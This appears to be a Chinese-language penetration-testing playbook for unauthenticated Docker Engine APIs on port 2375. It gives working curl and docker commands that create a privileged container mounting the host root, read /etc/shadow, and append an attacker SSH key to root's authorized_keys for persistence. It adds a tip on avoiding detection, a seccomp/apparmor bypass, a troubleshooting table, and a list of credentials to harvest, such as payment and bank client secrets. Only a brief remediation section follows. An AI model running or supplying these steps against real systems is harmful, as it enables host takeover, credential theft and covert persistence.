# Docker Engine API 2375 未鉴权 → 特权容器挂载宿主根 → 宿主 root 持久化

## 适用与影响面
dockerd 以 `-H tcp://0.0.0.0:2375`（或 daemon.json 中 `"hosts": ["tcp://0.0.0.0:2375"]`）监听，
且未启用 TLS 客户端认证（裸的 2375，而不是需要证书的 2376-https）。

命中等价于宿主 root：
- 创建 `Privileged:true` + `Binds:["/:/host"]` 容器 → 读写宿主全盘（/etc/shadow、SSH 私钥、业务配置）；
- `NetworkMode:host` / `PidMode:host` → 进宿主命名空间；
- 若目标是 Swarm 节点，则顺带拿到集群面（docker node ls / service update）。
- 宿主上常明文存放集成凭据（/etc/docker/prod/**、.env、yml），一次读全。

## 前置条件（经验判据）
1. 2375 可达（公网直出较少见，绝大多数情况要先拿到同网段落脚点，如 Web 命令执行 / SSRF / 已控跳板）。
2. 探测不需要任何凭据、不需要 API key。
3. 目标 sshd 通常同机运行；非标准端口（本例 56320）+ `PermitRootLogin yes` 时可直接用公钥登录，
   否则退回用容器侧命令执行（docker exec / 写 cron / 写 systemd）。

## 1) 未鉴权探测（只读，先确认是不是真的开了）
```bash
curl -sS --noproxy '*' http://<IP>:2375/version
# 200 {"Version":"29.7.2","ApiVersion":"1.55","KernelVersion":"5.10.0-46-amd64",...}
# 能返回 Version 即是裸 API，无需 Authorization 头

curl -sS --noproxy '*' "http://<IP>:2375/containers/json?all=1" | head -c 500
curl -sS --noproxy '*' http://<IP>:2375/images/json        # 记录已有镜像，后面直接复用
curl -sS --noproxy '*' http://<IP>:2375/info | head -c 800 # 看 Swarm 状态、容器数、root dir
```
判定要点：
- 带 `?all=1` 拿到容器清单 = 完整读权限，不是只读探针页面。
- API 版本不匹配时在路径前加版本号：`/v1.55/containers/json`；或 `?version=1.41`。
- 报 `client version too new` → 用 `curl` 指定低版本前缀重试。

## 2) 创建特权容器并挂载宿主根
```bash
# 2.1 create（注意 ?name= 冲突会 409，换名字即可）
curl -sS --noproxy '*' -X POST "http://<IP>:2375/containers/create?name=zzrun1" \
  -H 'Content-Type: application/json' -d '{
    "Image":"debian:bullseye",
    "User":"0:0",
    "Entrypoint":["/bin/sh"],
    "Cmd":["-c","id; hostname; ls /host; cat /host/etc/hostname"],
    "Tty":true,
    "HostConfig":{
      "Binds":["/:/host"],
      "Privileged":true,
      "NetworkMode":"host",
      "PidMode":"host"
    }
  }'
# 201 {"Id":"8f4654f5b009..."}

# 2.2 start + 读日志
curl -sS --noproxy '*' -X POST "http://<IP>:2375/containers/<ID>/start"
curl -sS --noproxy '*' "http://<IP>:2375/containers/<ID>/logs?stdout=1&stderr=1"
# uid=0(root) gid=0(root)
# <宿主主机名>
```
判据：`id` 回显 uid=0 且 `cat /host/etc/hostname` 的内容等于宿主主机名（不是容器随机名）。

镜像选择优先级：`/images/json` 里已存在的镜像 > 小而通用的镜像。
目标无外网出口时（本例 Docker 段访问 github/1.1.1.1 全部 000），只能用本地已有镜像，
硬写 `debian:bullseye` 会在 create 阶段报 `No such image` 或 start 后立刻 exit。

等价的 CLI 写法（有 docker 客户端时更省事）：
```bash
docker -H tcp://<IP>:2375 run --rm --privileged --net=host --pid=host \
  -v /:/host <local-image> sh -c 'id; hostname; cat /host/etc/shadow'
```

## 3) 写持久 root SSH 公钥（持久入口）
在特权容器内执行（把公钥换成自己的）：
```sh
mkdir -p /host/root/.ssh
echo 'ssh-ed25519 AAAA...zz-docker' >> /host/root/.ssh/authorized_keys
chmod 700 /host/root/.ssh
chmod 600 /host/root/.ssh/authorized_keys
ls -l /host/root/root/.ssh/authorized_keys    # 期望 -rw------- root root
```
注意：
- 必须同时修 `chmod 700/600`，否则 sshd 因 StrictModes 拒绝。
- 追加用 `>>`，不要 `>` 覆盖原有运维公钥（避免踩掉正常运维通道被发现）。
- 走 API 时把上述命令塞进 create 的 `Cmd` 里一次完成（`"/bin/sh","-c","..."`），
  比 3 次 exec 更稳，且 create→start→logs 三步就能拿到 KEY_WRITTEN 回显。

## 4) 验证持久入口
```bash
ssh -i ./key -p 56320 -o BatchMode=yes -o StrictHostKeyChecking=no root@<IP> \
  "id; hostname; hostname -I"
# uid=0(root) gid=0(root) grupos=0(root)
# <宿主主机名>
# <宿主 IP> 172.18.0.1 172.17.0.1

# 若是 Swarm 节点，顺手看集群面
ssh ... root@<master> "docker node ls; docker service ls"
# 三节点 Ready Active，其中一台 Leader
```

## 5) 落地后的高价值收割点（按顺序）
1. `cat /host/etc/shadow`（口令哈希，便于复用/比对，但不必破）。
2. 宿主上的业务凭据目录：`/etc/docker/prod/**`、`/opt/**/*.yml`、`*.env`、`docker-compose.yml`、
   Keycloak/DB 连接串、第三方支付/征信/银行接口的 clientId/clientSecret/JKS。这些通常**明文**，
   一次 `find /host -name '*.yml'` 即可全量拿到（入库/交付一律脱敏成 `<REDACTED>`）。
3. `docker ps --format '{{.Names}}\t{{.Image}}\t{{.Ports}}'` → 容器清单，找 Keycloak/JasperReports/MariaDB 一类配套。
4. 容器内数据库：`docker exec <db-container> mysql -uroot -e 'select user,host from mysql.user'`
   —— bitnami 镜像常见 `ALLOW_EMPTY_PASSWORD=yes`，`root@%` 空口令可直接进。
5. `docker node ls` / `docker service update` 可改生产服务（注意：改动即影响业务，需授权范围明确）。

## 失败/误报排查表
| 现象 | 原因 | 处理 |
|---|---|---|
| `connection refused` | 2375 未监听或端口被 ACL 拦 | 换 2376 试 TLS；确认从该网段可达（在跳板上 `nc -vz`） |
| curl 报 TLS/证书错误 | 是 2376 且强制客户端证书 | **不是本漏洞**，需要证书，放弃 |
| `404 page not found` | 路径缺 API 版本前缀 | 加 `/v1.41/...` |
| `409 Conflict` | 容器名已存在 | 换 name |
| create 报 `No such image` | 目标无外网且本地无该镜像 | 用 `/images/json` 里已有的镜像 |
| start 后 exit / 日志为空 | Cmd 写错或镜像无 /bin/sh | 改 `Entrypoint:["/bin/sh"]` + `Cmd` |
| SSH 登录仍 permission denied | StrictModes 因权限/目录不对 | 容器内 chmod 700 目录、600 文件；确认 sshd 端口与 PermitRootLogin |
| 特权模式被 seccomp/apparmor 限 | 部分加固镜像 | 换 `SecurityOpt:["seccomp=unconfined","apparmor=unconfined"]` |

## 修复建议
1. 禁用 `tcp://0.0.0.0:2375`：改 unix socket，或 2376 + TLS 客户端证书；2375 在防火墙全段阻断。
2. 清除宿主 root 的 authorized_keys 里被追加的公钥，轮换三节点 root 口令与全部宿主凭据。
3. 生产集成凭据改 Vault/KMS 注入，禁止在宿主目录明文存放。
4. 容器数据库设强口令、去掉 `ALLOW_EMPTY_PASSWORD`，限制在容器网络内。
5. Swarm 管理面限制 2377/7946/4789 来源。